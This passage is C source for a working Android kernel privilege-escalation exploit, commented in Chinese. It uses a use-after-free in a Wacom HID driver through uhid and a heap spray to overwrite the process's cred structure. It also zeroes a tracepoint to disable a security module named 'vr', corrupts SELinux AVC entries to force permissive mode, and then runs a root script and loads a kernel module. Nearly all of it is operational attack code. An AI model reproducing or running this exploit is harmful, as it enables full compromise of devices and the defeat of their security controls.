    printf("[+] prepared %s (0666)\n", ko_path);
    fflush(stdout);
}

/*
 * 清空并删掉 TMP_DIR（里面只会有 mksh 的 shXXXXXX.tmp）。
 * verbose=0 用于 prepare 时清上一轮残留，不打印。
 */
static int purge_tmp_dir(int verbose)
{
    DIR *d;
    struct dirent *de;
    char p[sizeof(TMP_DIR) + 256];
    int n = 0;

    d = opendir(TMP_DIR);
    if (!d)
        return 0;
    while ((de = readdir(d)) != NULL) {
        if (!strcmp(de->d_name, ".") || !strcmp(de->d_name, ".."))
            continue;
        snprintf(p, sizeof(p), "%s/%s", TMP_DIR, de->d_name);
        if (unlink(p) == 0)
            n++;
        else if (verbose)
            printf("[i] unlink %s: %s\n", p, strerror(errno));
    }
    closedir(d);
    if (rmdir(TMP_DIR) == 0) {
        if (verbose)
            printf("[+] removed %s (%d tmp file%s)\n",
                   TMP_DIR, n, n == 1 ? "" : "s");
    } else if (verbose) {
        printf("[i] rmdir %s: %s\n", TMP_DIR, strerror(errno));
    }
    if (verbose)
        fflush(stdout);
    return n;
}

/* atexit 的签名是 void(*)(void)，这里包一层 */
static void cleanup_tmp_dir(void)
{
    purge_tmp_dir(1);
}

/*
 * 必须在提权前调用：ruid=euid=2000 时 mkdir 出来的目录属主就是 2000，
 * mksh 的 access(W_OK|X_OK) 才认。提权后建会被 access() 按 ruid 判失败。
 */
static void prepare_tmp_dir(void)
{
    if (mkdir(TMP_DIR, 0700) < 0) {
        if (errno != EEXIST) {
            printf("[i] mkdir %s: %s\n", TMP_DIR, strerror(errno));
            return;
        }
        /* 上一轮被强杀留下的（可能还是 root 属主），清掉重建 */
        purge_tmp_dir(0);
        if (mkdir(TMP_DIR, 0700) < 0) {
            printf("[i] mkdir %s: %s\n", TMP_DIR, strerror(errno));
            return;
        }
    }
    if (access(TMP_DIR, W_OK | X_OK) < 0) {
        printf("[!] %s 对 ruid=%d 不可写: %s，heredoc 会回落到 /data/local\n",
               TMP_DIR, getuid(), strerror(errno));
    } else {
        printf("[+] TMPDIR -> %s (0700)\n", TMP_DIR);
    }
    fflush(stdout);
}

/* 做一次 UAF 写：把 8 字节固定词写到 target */
static int uaf_write(unsigned long long target, long spray_n, long spread_ms,
                     unsigned char *buf, int mode)
{
    int fd_t = -1, fd_p = -1;
    int rc = -1;

    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;

    if (uhid_create(fd_t, "wacom-pair-touch", PID_TOUCH, PHYS_PAIR,
                    rdesc_touch, sizeof(rdesc_touch)) < 0)
        goto out;
    usleep(800 * 1000);

    if (uhid_create(fd_p, "wacom-pair-pad", PID_PAD, PHYS_PAIR,
                    rdesc_pad, sizeof(rdesc_pad)) < 0)
        goto out;
    sleep(2);

    /* 状态位推到 1 */
    {
        unsigned char r[2] = { 0x02, 0x00 };

        uhid_report(fd_p, r, sizeof(r));
    }
    usleep(500 * 1000);

    phase("DESTROY_TOUCH");
    uhid_destroy(fd_t);
    fd_t = -1;
    usleep(500 * 1000);

    phase("SPRAY");
    build_fake_dev(buf, SPRAY_LEN, target, mode);
    if (spray_spread(spray_n, spread_ms, buf) < 0)
        goto out;
    usleep(100 * 1000);

    phase("TRIGGER");
    {
        /*
         * mode 2 要 value=1：报 TOUCHONOFF=0，驱动把 is_touch_on 置 0，
         * input_report_switch 收到的是 !0 = 1；假 dev 的 sw 位也要预置 0。
         * 其余模式要 value=0：报 1，is_touch_on=1，switch 得 0。
         */
        unsigned char r[2] = { 0x02, (mode == 2) ? 0x00 : 0x01 };

        uhid_report(fd_p, r, sizeof(r));
    }
    usleep(300 * 1000);
    rc = 0;

out:
    if (fd_p >= 0)
        uhid_destroy(fd_p);
    if (fd_t >= 0)
        uhid_destroy(fd_t);
    return rc;
}

/*
 * 模块是否已加载：1 = 已加载，0 = 没加载，-1 = 无法判定。
 * /proc/modules 首列就是模块名，这一路最准；打不开时退回 /sys/module/<name>。
 */
static int module_loaded(const char *name)
{
    char line[1024], mod[256], path[128];
    struct stat st;
    FILE *f;
    int hit = 0;

    if (!name || !*name || strlen(name) >= sizeof(mod))
        return -1;
    if (snprintf(path, sizeof(path), "/sys/module/%s", name) >= (int)sizeof(path))
        return -1;

    f = fopen("/proc/modules", "r");
    if (!f) {
        if (stat(path, &st) == 0)
            return S_ISDIR(st.st_mode) ? 1 : 0;
        return -1;
    }
    while (fgets(line, sizeof(line), f)) {
        if (sscanf(line, "%255s", mod) == 1 && !strcmp(mod, name)) {
            hit = 1;
            break;
        }
    }
    fclose(f);

    if (hit)
        return 1;
    if (stat(path, &st) == 0)
        return S_ISDIR(st.st_mode) ? 1 : 0;
    return (errno == ENOENT) ? 0 : -1;
}

/*
 * vr.ko 会把 probe 挂在 __tracepoint_sys_exit 上，任何 euid 变成 0 的任务在
 * 系统调用出口都会被它杀掉，所以必须在改 cred（euid=0）之前把
 * __tracepoint_sys_exit->funcs 清 0。写 0 幂等，且不依赖回读：
 * trace 对 shell 不可读，读失败再跳过等于永远中和不掉 vr。
 *
 * 运行期地址 = __tracepoint_sys_exit 链接地址 + slide + funcs 偏移；
 * slide 仍由 ksys_write 的 lr 反推（LINK_KSYS_WRITE_LR）。UAF 写本身判断不了
 * 回收有没有命中，所以成功发出就停，只有 UHID 出错才重试。
 */
static void defuse_vr_trace_exit(unsigned char *buf, long spray_n, long spread_ms)
{
    unsigned long long addr, slide;
    int i, done = 0;

    if (module_loaded("vr") != 1) {
        printf("[*] vr module not loaded, skip __tracepoint_sys_exit->funcs\n");
        return;
    }
    if (!LINK_TRACE_SYS_EXIT || !OFF_TRACEPOINT_FUNCS) {
        fprintf(stderr, "[-] vr loaded, but JSON lacks LINK_TRACE_SYS_EXIT/"
                        "OFF_TRACEPOINT_FUNCS, cannot neutralize\n");
        return;
    }
    if (!LINK_KSYS_WRITE_LR) {
        fprintf(stderr, "[-] vr loaded, but JSON lacks LINK_KSYS_WRITE_LR, "
                        "cannot compute slide\n");
        return;
    }

    slide = read_slide();
    if (!slide || (slide & 0x1fffffULL)) {
        fprintf(stderr, "[-] vr: slide=0x%llx unusable, skip funcs clearing\n", slide);
        return;
    }

    addr = LINK_TRACE_SYS_EXIT + slide + OFF_TRACEPOINT_FUNCS;
    if (addr < 0xffffff8000000000ULL) {
        fprintf(stderr, "[-] vr: funcs address 0x%llx is not a kernel address, skip\n", addr);
        return;
    }
    printf("[*] vr loaded: clearing __tracepoint_sys_exit->funcs @ 0x%llx"
           " (tp+0x%x, slide=0x%llx)\n", addr, OFF_TRACEPOINT_FUNCS, slide);

    for (i = 1; i <= 3 && !done; i++) {
        int rc = uaf_write(addr, spray_n, spread_ms, buf, 1);

        /* 每轮都是独立 UAF，槽位必须重新回收 */
        spray_drain();
        usleep(200 * 1000);
        if (rc < 0) {
            fprintf(stderr, "[-] vr zero-write attempt %d/3 failed (UHID error)\n", i);
            continue;
        }
        done = 1;
        printf("[+] vr zero-write attempt %d/3 sent (blind write, no readback)\n", i);
    }
    if (!done)
        fprintf(stderr, "[-] failed to clear __tracepoint_sys_exit->funcs\n");
}

int main(int argc, char **argv)
{
    unsigned long long cred = 0, target;
    long spray_n = 4096, spread_ms = 300;
    unsigned char *buf;
    char probe[256];
    int script_rc = 0;
    int i;

    if (argc < 2 || argc > 3) {
        fprintf(stderr, "usage: %s <script.sh> [module.ko]\n", argv[0]);
        done_marker();
        return 1;
    }

    /* 偏移只认这个脚本里的 JSON；同一个路径也是 root 后要 source 的脚本 */
    if (!kernel_offsets_load_from_sh(argv[1])) {
        fprintf(stderr, "[-] cannot read kernel offsets JSON from %s\n", argv[1]);
        done_marker();
        return 1;
    }

    /* ko 路径：第二个参数可显式指定，缺省 <script>.ko */
    if (argc == 3 && argv[2][0] != '\0')
        snprintf(g_ko_path, sizeof(g_ko_path), "%s", argv[2]);
    else
        snprintf(g_ko_path, sizeof(g_ko_path), "%s.ko", argv[1]);

    buf = malloc(SPRAY_LEN);
    if (!buf) {
        fprintf(stderr, "[-] malloc failed\n");
        done_marker();
        return 1;
    }

    phase("START");
    printf("[*] uid=%d euid=%d\n", getuid(), geteuid());
    printf("[*] script=%s\n", g_root_script_path);
    printf("[*] ko=%s\n", g_ko_path);

    /*
     * 必须在提权前建 TMPDIR，否则属主是 root，mksh 的 access() 不认。
     * 退出时（含失败路径）由 atexit 清掉目录和里面的 shXXXXXX.tmp。
     */
    prepare_tmp_dir();
    atexit(cleanup_tmp_dir);

    /*
     * 上一轮若被强杀，kprobe_events 里可能留着本工具建过的事件；先统一收掉，
     * 免得残留探针在本次运行期间继续触发。此时还是 uid=2000，不清缓冲区。
     */
    trace_cleanup(0);

    /*
     * 挂一次 __set_task_comm 探针，用 offset 读出本进程 cred 的绝对地址。
     * cred 地址是 kprobe 直接给的；KASLR slide 只在后面写 AVC 节点时用一次。
     */
    trace_write(TRACE_DIR "/trace", "", 0);
    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vtc\n", 1);

    snprintf(probe, sizeof(probe),
             "p:irq/vtc __set_task_comm tsk=%%x0:x64 "
             "cred=+0x%x(%%x0):x64 comm=$comm:string\n",
             (unsigned int)OFF_TASK_CRED);
    if (trace_write(TRACE_DIR "/kprobe_events", probe, 1) < 0) {
        fprintf(stderr, "[-] attach cred probe failed\n");
        free(buf);
        done_marker();
        return 1;
    }
    trace_write(TRACE_DIR "/events/irq/enable", "1\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "1\n", 0);
    usleep(200 * 1000);

    cred = read_self_cred();

    trace_write(TRACE_DIR "/kprobe_events", "-:irq/vtc\n", 1);
    trace_write(TRACE_DIR "/events/irq/enable", "0\n", 0);
    trace_write(TRACE_DIR "/tracing_on", "0\n", 0);

    if (!cred) {
        fprintf(stderr, "[-] no cred captured from trace\n");
        free(buf);
        done_marker();
        return 1;
    }
    printf("[+] cred=0x%llx\n", cred);

    if (spray_setup() < 0) {
        free(buf);
        done_marker();
        return 1;
    }

    /*
     * vr.ko 挂着 sys_exit probe：euid 一旦变 0，之后每个 syscall 出口都会
     * 被它杀掉。必须在下面改 cred 之前把 __tracepoint_sys_exit->funcs 清 0。
     */
    phase("VR");
    defuse_vr_trace_exit(buf, spray_n, spread_ms);

    {
        const struct {
            uint32_t off;
            const char *name;
        } targets[] = {
            { OFF_CRED_SGID,          "sgid/euid" },
            { OFF_CRED_EGID,          "egid/fsuid" },
            { OFF_CRED_CAP_PERMITTED, "cap_permitted" },
            { OFF_CRED_CAP_EFFECTIVE, "cap_effective" },
            { OFF_CRED_CAP_BSET,      "cap_bset" },
        };

        /*
         * 这一轮只是把三个 cap 字段清成已知值；bit16 由后面 -2 错位的
         * mode 2 写补上，开关词本身表达不出 bit16。
         */
        for (i = 0; i < (int)(sizeof(targets) / sizeof(targets[0])); i++) {
            target = cred + targets[i].off;
            printf("[*] round %d/%zu: cred+0x%x (%s) -> 0x%llx\n",
                   i + 1, sizeof(targets) / sizeof(targets[0]),
                   targets[i].off, targets[i].name, target);
            if (uaf_write(target, spray_n, spread_ms, buf, 0) < 0)
                fprintf(stderr, "[-] round %d UAF write failed\n", i + 1);

            /* 每一轮都是独立 UAF，槽位必须重新回收 */
            spray_drain();
            usleep(200 * 1000);
        }
    }

    /*
     * 最关键的是 cap_permitted：insmod 是 execve 出来的新进程，内核按
     * pP' = pP ∩ bset 重算 permitted，再由 pP' 得到 effective，本进程里改
     * effective / bset 都跨不过 execve。
     *
     * round 3 的整字写落进去的是开关词 0x000e0005，恒缺 bit16；改用错 2 字节
     * 的 mode 2 词（05 00 0e 00 01 00 00 00），让 0x0e 落进 cap[0] 低 16 位、
     * 0x01 落进高 16 位，得到 0x0001000e（bit1 DAC_OVERRIDE + bit16）。
     */
    target = cred + OFF_CRED_CAP_PERMITTED - 2;
    printf("[*] patch permitted bit16: cred+0x%x -> 0x%llx\n",
           OFF_CRED_CAP_PERMITTED - 2, target);
    if (uaf_write(target, spray_n, spread_ms, buf, 2) < 0)
        fprintf(stderr, "[-] permitted bit16 UAF write failed\n");
    spray_drain();
    usleep(200 * 1000);

    /*
     * 顺手补 cap_inheritable / cap_ambient：开了 SECURE_NOROOT 或
     * no_new_privs 的机器，execve 会把 pE' 重算成 pA'（= pA ∩ pP' ∩ pI），
     * 只有 permitted 还不够。
     *
     * 落点由 JSON 的 OFF_CRED_CAP_INHERITABLE 给；0 = 未配置，跳过。
     */
    {
        uint32_t off = OFF_CRED_CAP_INHERITABLE;

        if (off < 2 || off >= OFF_CRED_CAP_PERMITTED) {
            printf("[*] skip inheritable: off=0x%x 不可用\n", off);
        } else {
            target = cred + off - 2;
            printf("[*] patch inheritable: cred+0x%x -> 0x%llx\n",
                   off - 2, target);
            if (uaf_write(target, spray_n, spread_ms, buf, 2) < 0)
                fprintf(stderr, "[-] cap_inheritable UAF write failed\n");
            spray_drain();
            usleep(200 * 1000);
        }
    }

    /* cap_effective 只影响本进程，写成同一个值，方便 dump_caps 核对。 */
    target = cred + OFF_CRED_CAP_EFFECTIVE - 2;
    printf("[*] patch CAP_SYS_MODULE: cred+0x%x -> 0x%llx\n",
           OFF_CRED_CAP_EFFECTIVE - 2, target);
    if (uaf_write(target, spray_n, spread_ms, buf, 2) < 0)
        fprintf(stderr, "[-] CAP_SYS_MODULE UAF write failed\n");
    spray_drain();
    usleep(200 * 1000);

    /*
     * cap_bset 是 permitted 的上限（pP' = pP ∩ bset）：bset 里没有 bit16，
     * 上面刚写好的 permitted 一样会被削掉。用同样的错 2 字节落点把它也写成
     * 0x0001000e，保证 execve 之后 bit16 还在。
     */
    target = cred + OFF_CRED_CAP_BSET - 2;
    printf("[*] patch bset bit16: cred+0x%x -> 0x%llx\n",
           OFF_CRED_CAP_BSET - 2, target);
    if (uaf_write(target, spray_n, spread_ms, buf, 2) < 0)
        fprintf(stderr, "[-] cap_bset UAF write failed\n");
    spray_drain();
    usleep(200 * 1000);

    /* cap_ambient 给 no_new_privs 场景兜底；落点由 JSON 给，0 = 跳过。 */
    {
        uint32_t off = OFF_CRED_CAP_AMBIENT;

        if (off < 2 || off <= OFF_CRED_CAP_BSET) {
            printf("[*] skip ambient: off=0x%x 不可用\n", off);
        } else {
            target = cred + off - 2;
            printf("[*] patch ambient bit16: cred+0x%x -> 0x%llx\n",
                   off - 2, target);
            if (uaf_write(target, spray_n, spread_ms, buf, 2) < 0)
                fprintf(stderr, "[-] cap_ambient UAF write failed\n");
            spray_drain();
            usleep(200 * 1000);
        }
    }

    /*
     * insmod 的第二道门是 SELinux：shell 域没有 module_load / kernel_read_file
     * 授权。优先用 avc_lookup 的 kretprobe 直接拿节点（5.10~6.12 符号还在）；
     * 6.18 的 avc_lookup 被 LTO 内联，才退回 hash+slide：清槽后重新触发一次
     * setenforce 拒绝，让目标节点成为表头；把 avd.flags 写成 0x000e0005
     * （bit0 = AVD_FLAGS_PERMISSIVE），再写 enforce=0。
     */
    {
        unsigned long long slide = 0, avc_base = 0;
        unsigned int ssid = 0, hash;
        struct avc_state st, st2;
        int attempt;
        unsigned long long node = 0;

        phase("SELINUX");
        st.ssid = 0;
        st.avd = 0;
        st.flags = 0;

        st = probe_avc_state("p3sid");
        ssid = st.ssid;
        hash = (ssid ^ (2u << 2) ^ (1u << 4)) & 511u;
        printf("[*] WARMUP: ssid=%u avd=0x%llx avd.flags=0x%x hash=%u\n",
               st.ssid, st.avd, st.flags, hash);

        if (!ssid) {
            fprintf(stderr, "[-] no ssid, skip AVC node write\n");
        } else if (read_enforce() == 0) {
            printf("[+] SELinux already permissive, skip AVC\n");
        } else {
            node = probe_avc_lookup(ssid);

            if (node) {
                for (attempt = 0; attempt < AVC_ATTEMPTS; attempt++) {
                    if (attempt) {
                        printf("[*] AVC retry %d (re-lookup)\n", attempt);
                        node = probe_avc_lookup(ssid);
                        if (!node)
                            break;
                    }

                    printf("[*] avc_node=0x%llx  target=0x%llx\n",
                           node, node + OFF_NODE_FLAGS);
                    if (uaf_write(node + OFF_NODE_FLAGS, spray_n, spread_ms,
                                  buf, 0) < 0)
                        fprintf(stderr, "[-] avc_node UAF write failed\n");
                    spray_drain();
                    usleep(200 * 1000);

                    st2 = probe_avc_state("p3enf");
                    printf("[*] VERIFY: avd.flags=0x%x (before 0x%x)\n",
                           st2.flags, st.flags);
                    if (st2.flags || read_enforce() == 0)
                        break;
                }
            } else if (read_enforce() == 0) {
                /* probe_avc_lookup() 里的 try_enforce() 已经成功，不用再改 AVC */
                printf("[+] setenforce already succeeded, skip hash+slide\n");
            } else if (!slide_avc_allowed()) {
                /*
                 * 非 6.18 又没有 avc_lookup 时，硬编码的 LINK_* 不适用。
                 * 宁可跳过 SELinux，也不拿错误 slide 去写内核。
                 */
                fprintf(stderr,
                        "[-] avc_lookup unavailable, and kernel is not 6.18/"
                        "ALLOW_SLIDE_AVC not enabled, skip hash+slide\n");
            } else {
                printf("[*] avc_lookup returned no node, fall back to hash+slide\n");
                slide = read_slide();
                if (!slide || (slide & 0x1fffffULL)) {
                    fprintf(stderr, "[-] slide=0x%llx unusable, skip SELinux\n",
                            slide);
                } else {
                    avc_base = LINK_SELINUX_AVC + slide;
                    if (avc_base < 0xffffff8000000000ULL) {
                        fprintf(stderr,
                                "[-] selinux_avc=0x%llx is not a kernel address, skip\n",
                                avc_base);
                        avc_base = 0;
                    }
                }

                if (avc_base) {
                    printf("[+] slide=0x%llx  selinux_avc=0x%llx\n",
                           slide, avc_base);

                    for (attempt = 0; attempt < AVC_ATTEMPTS; attempt++) {
                        unsigned long long slot = avc_base +
                                                  (unsigned long long)OFF_AVC_SLOTS +
                                                  (unsigned long long)hash * 8;

                        if (attempt)
                            printf("[*] AVC retry %d\n", attempt);

                        /* 槽首未必是目标决策，先清空再让 setenforce 重建 */
                        if (uaf_write(slot, spray_n, spread_ms, buf, 1) < 0)
                            fprintf(stderr, "[-] failed to clear AVC slot\n");
                        spray_drain();
                        usleep(200 * 1000);

                        try_enforce();

                        node = read_avc_node(ssid);
                        printf("[*] avc_node=0x%llx  target=0x%llx\n",
                               node, node + OFF_NODE_FLAGS);
                        if (!node || node < 0xffffff8000000000ULL) {
                            fprintf(stderr, "[-] no valid kernel pointer in slot\n");
                            continue;
                        }

                        if (uaf_write(node + OFF_NODE_FLAGS, spray_n, spread_ms,
                                      buf, 0) < 0)
                            fprintf(stderr, "[-] avc_node UAF write failed\n");
                        spray_drain();
                        usleep(200 * 1000);

                        st2 = probe_avc_state("p3enf");
                        printf("[*] VERIFY: avd.flags=0x%x (before 0x%x)\n",
                               st2.flags, st.flags);
                        if (st2.flags || read_enforce() == 0)
                            break;
                    }
                }
            }
        }

        phase("ENFORCE");
        if (try_enforce() == 0) {
            int bypass_rc;

            dprintf(STDOUT_FILENO, "[XR99491] *** SELINUX IS NOW PERMISSIVE (enforcing=0) ***\n");
            bypass_rc = check_oplus_device_bypass();
            dprintf(STDOUT_FILENO, "[XR99491] check_oplus_device_bypass -> %d\n", bypass_rc);
        } else {
            fprintf(stderr, "[!] SELinux still Enforcing, insmod in script will hit EPERM\n");
        }
    }

    phase("CHECK");
    printf("[*] uid=%d euid=%d\n", getuid(), geteuid());
    printf("[*] SELinux enforce=%d\n", read_enforce());
    dump_caps();
    {
        int prm = status_cap_bit("CapPrm:", 16);
        int eff = status_cap_bit("CapEff:", 16);

        printf("[*] CAP_SYS_MODULE(bit16): prm=%d eff=%d\n", prm, eff);
        if (prm != 1)
            fprintf(stderr,
                    "[!] cap_permitted 缺 bit16：execve 后 insmod 必 EPERM\n");
    }

    /*
     * 所有探针都已用完，统一反注册；已 root（fsuid=0）时顺手清空 trace
     * 缓冲区，免得 cred/avd 等内核地址留在里面。失败路径同样能删掉探针。
     */
    trace_cleanup(geteuid() == 0);

    if (geteuid() != 0) {
        fprintf(stderr, "[-] privilege escalation failed, euid still %d\n", geteuid());
        free(buf);
        done_marker();
        return 1;
    }

    /* 提权到手后把本进程的 comm 改成 SKROOT_COMM */
    phase("COMM");
    set_self_comm();

    phase("ROOT_SCRIPT");
    /* 只有本进程有 DAC_OVERRIDE，ko 目标必须先由这里建好 */
    prepare_ko_target(g_ko_path);
    printf("[+] running script (release only): %s\n", g_root_script_path);
    fflush(stdout);
    script_rc = run_root_script();
    (void)insmod_ko(g_ko_path);

    free(buf);
    /* 正常路径先清掉 TMPDIR，marker 之后就不再有输出；失败路径交给 atexit */
    cleanup_tmp_dir();
    done_marker();
    return script_rc >= 0 ? script_rc : 1;
}

